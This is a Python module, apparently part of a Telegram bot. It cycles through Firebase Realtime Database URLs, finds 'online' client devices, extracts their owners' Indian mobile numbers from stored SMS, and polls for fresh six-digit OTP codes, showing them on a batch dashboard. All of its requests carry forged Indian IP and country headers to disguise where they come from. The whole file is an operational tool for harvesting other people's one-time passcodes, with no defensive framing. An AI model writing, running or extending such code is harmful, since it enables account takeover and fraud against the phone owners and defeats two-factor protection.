import asyncio
import gc
import html
import os
import random
import re
import time
from datetime import datetime, timedelta, timezone
from typing import Any

import aiohttp

IST = timezone(timedelta(hours=5, minutes=30))
DEFAULT_COUNTRY_IST = os.getenv("COUNTRY_IST", "India").strip() or "India"
DEFAULT_LOCATION_IST = os.getenv("LOCATION_IST", "India").strip() or "India"
DEFAULT_LATITUDE_IST = os.getenv("LATITUDE_IST", "20.5937").strip() or "20.5937"
DEFAULT_LONGITUDE_IST = os.getenv("LONGITUDE_IST", "78.9629").strip() or "78.9629"

INDIA_SAMPLE_IPS = [
    "49.36.128.14",
    "103.21.244.10",
    "117.198.112.45",
    "152.58.42.19",
    "182.73.128.88",
]

PUSH_CHARS = "-0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz"


def now_ist_12h_str() -> str:
    """Strict 12-hour IST format with AM/PM."""
    return datetime.now(IST).strftime("%Y-%m-%d %I:%M:%S %p IST")


def format_ist_12h(dt: datetime) -> str:
    return dt.astimezone(IST).strftime("%I:%M:%S %p IST")


def india_spoof_headers(
    location: str = DEFAULT_LOCATION_IST,
    latitude: str = DEFAULT_LATITUDE_IST,
    longitude: str = DEFAULT_LONGITUDE_IST,
) -> dict[str, str]:
    fake_in_ip = random.choice(INDIA_SAMPLE_IPS)
    return {
        "X-Forwarded-For": fake_in_ip,
        "X-Real-IP": fake_in_ip,
        "CF-IPCountry": "IN",
        "X-Country-Code": "IN",
        "X-IP-Country": "IN",
        "X-Region": "IN",
        "X-Timezone": "Asia/Kolkata",
        "X-Location": location,
        "X-Latitude": str(latitude),
        "X-Longitude": str(longitude),
        "Accept-Language": "en-IN,hi-IN;q=0.9,en;q=0.8",
    }


def geo_india_dict(
    location: str = DEFAULT_LOCATION_IST,
    latitude: str = DEFAULT_LATITUDE_IST,
    longitude: str = DEFAULT_LONGITUDE_IST,
    country: str = DEFAULT_COUNTRY_IST,
) -> dict[str, Any]:
    return {
        "country": country,
        "location": location,
        "latitude": str(latitude),
        "longitude": str(longitude),
        "timezone": "Asia/Kolkata (UTC+05:30)",
        "time_format": "12-hour",
        "timestamp_ist_12h": now_ist_12h_str(),
    }


def ist_meta_line(
    location: str = DEFAULT_LOCATION_IST,
    latitude: str = DEFAULT_LATITUDE_IST,
    longitude: str = DEFAULT_LONGITUDE_IST,
    country: str = DEFAULT_COUNTRY_IST,
) -> str:
    loc = html.escape(location or DEFAULT_LOCATION_IST)
    ctry = html.escape(country or DEFAULT_COUNTRY_IST)
    lat = html.escape(str(latitude or DEFAULT_LATITUDE_IST))
    lon = html.escape(str(longitude or DEFAULT_LONGITUDE_IST))
    return (
        f"🇮🇳 <b>{ctry}</b> ({loc}) • Lat: <code>{lat}</code>, Lon: <code>{lon}</code>\n"
        f"🕒 <b>IST (12h):</b> <code>{now_ist_12h_str()}</code>"
    )


def parse_firebase_links(text: str) -> list[str]:
    found_links = []
    for part in re.split(r"[\s,\n]+", text or ""):
        clean = part.strip()
        if not clean or clean.startswith("#"):
            continue
        clean = re.sub(r"https?://", "", clean)
        clean = clean.split("https:")[0].split("http:")[0].split(":")[0].strip("/")
        if clean and ("firebaseio.com" in clean or "firebasedatabase.app" in clean):
            url = f"https://{clean}/"
            if url not in found_links:
                found_links.append(url)
    return found_links


def extract_all_phones(messages_dict) -> list[str]:
    """Extracts unique 10-digit Indian mobile numbers (newest first)."""
    if not messages_dict:
        return []
    ordered = []
    seen = set()

    if isinstance(messages_dict, dict):
        items = list(reversed(list(messages_dict.values())))
    elif isinstance(messages_dict, list):
        items = list(reversed(messages_dict))
    else:
        items = [messages_dict]

    for item in items:
        if isinstance(item, dict):
            priority_parts = [
                str(item.get(k) or "")
                for k in ("phone", "number", "mobile", "phoneNumber", "recipient", "to", "address", "sender", "title")
            ]
            body_parts = [str(item.get(k) or "") for k in ("body", "message", "msg", "text")]
            chunks = priority_parts + body_parts
        else:
            chunks = [str(item)]

        for chunk in chunks:
            for match in re.findall(r"\b(?:\+91|91|0)?([6-9]\d{9})\b", chunk):
                if match not in seen:
                    seen.add(match)
                    ordered.append(match)
    return ordered


def extract_otp_code(msg_text: str) -> str | None:
    txt = str(msg_text or "")
    for match in re.findall(r"\b(\d{6})\b", txt):
        if match not in {"000000", "111111", "123456", "999999"}:
            return match
    return None


def decode_firebase_push_id_12h(push_id: str) -> str | None:
    try:
        if not isinstance(push_id, str) or len(push_id) < 8:
            return None
        ts = 0
        for ch in push_id[:8]:
            idx = PUSH_CHARS.find(ch)
            if idx == -1:
                return None
            ts = ts * 64 + idx
        if ts > 1500000000000:
            dt = datetime.fromtimestamp(ts / 1000.0, tz=IST)
            return format_ist_12h(dt)
    except Exception:
        pass
    return None


class AutoFirebaseBatchRunner:
    """
    Firebase auto-batch mode runner modeled after bot(2).py's Firebase batching logic:
    - Validates Firebase RTDB URLs
    - Finds online devices (`status == True`) and groups 1 candidate per unique `cid`
    - Captures pre-batch message `known_keys` so only new messages are detected
    - Runs batches of `batch_size` and auto-switches to the next Firebase DB
    - Displays India geo metadata and strict 12-hour IST timestamps
    """

    def __init__(
        self,
        bot_instance: Any,
        chat_id: int,
        message_id: int,
        firebase_dbs: list[str],
        batch_size: int = 5,
        msg_limit: int = 25,
        location: str = DEFAULT_LOCATION_IST,
        latitude: str = DEFAULT_LATITUDE_IST,
        longitude: str = DEFAULT_LONGITUDE_IST,
        country: str = DEFAULT_COUNTRY_IST,
        worker_fn=None,
        reply_markup: Any = None,
    ):
        self.bot = bot_instance
        self.chat_id = chat_id
        self.message_id = message_id
        self.firebase_dbs = list(firebase_dbs)
        self.batch_size = max(1, int(batch_size))
        self.msg_limit = msg_limit
        self.location = location
        self.latitude = str(latitude)
        self.longitude = str(longitude)
        self.country = country
        self.worker_fn = worker_fn or self._default_worker
        self.reply_markup = reply_markup
        self._last_edit = 0.0
        self._last_text = ""

    async def _default_worker(self, item: dict) -> dict:
        """
        Polls `messages/<cid>` for new keys added after `known_keys` and extracts any 6-digit code.
        """
        fb_url = item["firebase_url"]
        cid = item["cid"]
        known_keys = item.get("known_keys") or set()
        headers = india_spoof_headers(self.location, self.latitude, self.longitude)

        async with aiohttp.ClientSession() as session:
            for _ in range(10):
                await asyncio.sleep(2.0)
                try:
                    async with session.get(
                        f'{fb_url}messages/{cid}.json?orderBy="$key"&limitToLast=15',
                        headers=headers,
                        timeout=5,
                    ) as resp:
                        if resp.status == 200:
                            msgs = await resp.json()
                            if isinstance(msgs, dict):
                                for m_key, m_val in msgs.items():
                                    if m_key not in known_keys and isinstance(m_val, dict):
                                        body = str(
                                            m_val.get("body")
                                            or m_val.get("message")
                                            or m_val.get("msg")
                                            or ""
                                        )
                                        code = extract_otp_code(body)
                                        if code:
                                            return {
                                                "ok": True,
                                                "otp": code,
                                                "status": f"✅ Code [{code}] ({now_ist_12h_str()})",
                                            }
                except Exception:
                    pass

        return {
            "ok": False,
            "otp": None,
            "status": f"⏳ No New Code ({now_ist_12h_str()})",
        }

    async def _fetch_json(self, session: aiohttp.ClientSession, url: str, timeout_sec: int = 7):
        headers = india_spoof_headers(self.location, self.latitude, self.longitude)
        for attempt in range(2):
            try:
                async with session.get(url, headers=headers, timeout=timeout_sec) as resp:
                    if resp.status == 200:
                        return await resp.json()
            except Exception:
                if attempt == 0:
                    await asyncio.sleep(0.35)
        return None

    async def _edit_msg(self, text: str):
        def _do():
            try:
                self.bot.edit_message_text(
                    chat_id=self.chat_id,
                    message_id=self.message_id,
                    text=text,
                    reply_markup=self.reply_markup,
                    parse_mode="HTML",
                )
            except Exception:
                pass

        await asyncio.to_thread(_do)

    async def _render(self, panel_name: str, fb_idx: int, total_dbs: int, batch_num: int, slots: list[dict], force: bool = False):
        now = time.time()
        if not force and (now - self._last_edit < 1.0):
            return

        done_cnt = sum(1 for s in slots if s["done"])
        ok_cnt = sum(1 for s in slots if s["ok"])
        fail_cnt = sum(1 for s in slots if s["done"] and not s["ok"])

        lines = []
        for i, s in enumerate(slots, start=1):
            last4 = s["phone"][-4:] if len(s["phone"]) >= 4 else s["phone"]
            cid_short = s["cid"][:12]
            otp_tag = f" [{s['otp']}]" if s.get("otp") else ""
            lines.append(
                f"<code>[{i:02d}] …{html.escape(last4)} ({html.escape(cid_short)}){html.escape(otp_tag)}</code>  {s['status']}"
            )

        board = (
            f"⚡ <b>AUTO FIREBASE BATCH #{batch_num}</b>\n\n"
            f"🔥 <b>Firebase DB:</b> <code>{html.escape(panel_name)}</code> ({fb_idx + 1}/{total_dbs})\n"
            f"📊 <b>Batch Slots:</b> {done_cnt}/{len(slots)} (🟢 {ok_cnt} | 🔴 {fail_cnt})\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"{chr(10).join(lines) if lines else '<i>Scanning online devices...</i>'}\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"{ist_meta_line(self.location, self.latitude, self.longitude, self.country)}"
        )

        if board == self._last_text:
            return
        await self._edit_msg(board)
        self._last_edit = time.time()
        self._last_text = board

    async def run(self, stop_flag_fn):
        used_cids = set()
        used_phones = set()
        working_dbs: list[str] = []
        all_processed = []

        async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=40)) as session:
            await self._edit_msg(
                f"🔍 <b>Validating {len(self.firebase_dbs)} Firebase DB(s)...</b>\n\n"
                f"{ist_meta_line(self.location, self.latitude, self.longitude, self.country)}"
            )
            for db_url in self.firebase_dbs:
                if not stop_flag_fn():
                    break
                shallow = await self._fetch_json(session, f"{db_url}clients.json?shallow=true", timeout_sec=6)
                if isinstance(shallow, dict) and shallow:
                    working_dbs.append(db_url)

            if not working_dbs:
                return {"batches_run": 0, "processed": [], "working_dbs": 0}

            fb_index = 0
            batch_num = 0

            while stop_flag_fn():
                batch_candidates = []
                seen_in_batch = set()

                while fb_index < len(working_dbs) and stop_flag_fn():
                    fb_url = working_dbs[fb_index]
                    panel_name = fb_url.split("//")[1].split(".")[0]
                    db_short = panel_name[:8]

                    clients_data = await self._fetch_json(session, f"{fb_url}clients.json", timeout_sec=8)
                    if not isinstance(clients_data, dict):
                        clients_data = {}

                    online_cids = [
                        cid
                        for cid, cdata in clients_data.items()
                        if cid not in used_cids
                        and isinstance(cdata, dict)
                        and (cdata.get("status") is True or str(cdata.get("status")).lower() == "true")
                    ]
                    del clients_data
                    gc.collect()

                    for cid in online_cids:
                        if cid in seen_in_batch or cid in used_cids:
                            continue

                        msgs = await self._fetch_json(
                            session,
                            f'{fb_url}messages/{cid}.json?orderBy="$key"&limitToLast={self.msg_limit}',
                            timeout_sec=6,
                        )
                        phones = [
                            "+91" + p
                            for p in extract_all_phones(msgs)
                            if ("+91" + p) not in used_phones
                        ]
                        if phones:
                            known_keys_raw = await self._fetch_json(
                                session, f"{fb_url}messages/{cid}.json?shallow=true", timeout_sec=5
                            )
                            known_keys = set(known_keys_raw.keys()) if isinstance(known_keys_raw, dict) else set()
                            batch_candidates.append({
                                "firebase_url": fb_url,
                                "db_panel_name": panel_name,
                                "db_short_id": db_short,
                                "cid": cid,
                                "phone": phones[0],
                                "known_keys": known_keys,
                                "msgs": msgs,
                                "geo": geo_india_dict(self.location, self.latitude, self.longitude, self.country),
                            })
                            seen_in_batch.add(cid)

                        if len(batch_candidates) >= self.batch_size:
                            break

                    if batch_candidates:
                        break

                    prev_panel = panel_name
                    fb_index += 1
                    if fb_index < len(working_dbs):
                        next_panel = working_dbs[fb_index].split("//")[1].split(".")[0]
                        await self._edit_msg(
                            f"🔄 <b>Auto-Switching Firebase DB ({fb_index + 1}/{len(working_dbs)}):</b> "
                            f"<code>{html.escape(next_panel)}</code>\n"
                            f"<i>No remaining online candidates in {html.escape(prev_panel)}.</i>\n\n"
                            f"{ist_meta_line(self.location, self.latitude, self.longitude, self.country)}"
                        )
                        await asyncio.sleep(1.0)

                if not batch_candidates:
                    break

                batch_num += 1
                panel_name = batch_candidates[0]["db_panel_name"]
                slots = []
                for cand in batch_candidates:
                    used_cids.add(cand["cid"])
                    used_phones.add(cand["phone"])
                    slots.append({
                        **cand,
                        "otp": None,
                        "status": f"⏳ Polling ({now_ist_12h_str()})",
                        "done": False,
                        "ok": False,
                    })

                await self._render(panel_name, fb_index, len(working_dbs), batch_num, slots, force=True)

                async def _run_slot(idx: int):
                    s = slots[idx]
                    try:
                        res = await self.worker_fn(s)
                        if isinstance(res, dict):
                            if res.get("otp"):
                                s["otp"] = str(res["otp"])
                            s["ok"] = bool(res.get("ok", True))
                            s["status"] = res.get("status") or f"✅ Done ({now_ist_12h_str()})"
                        else:
                            s["ok"] = bool(res)
                            s["status"] = f"✅ Done ({now_ist_12h_str()})" if s["ok"] else f"❌ Failed ({now_ist_12h_str()})"
                    except Exception as exc:
                        s["ok"] = False
                        s["status"] = f"❌ Error: {html.escape(str(exc)[:25])}"
                    finally:
                        s["done"] = True
                        await self._render(panel_name, fb_index, len(working_dbs), batch_num, slots)

                await asyncio.gather(*(_run_slot(i) for i in range(len(slots))))
                all_processed.extend(slots)
                await self._render(panel_name, fb_index, len(working_dbs), batch_num, slots, force=True)
                del batch_candidates
                gc.collect()

                if stop_flag_fn():
                    await asyncio.sleep(1.0)

        return {
            "batches_run": batch_num,
            "processed": all_processed,
            "working_dbs": len(working_dbs),
        }
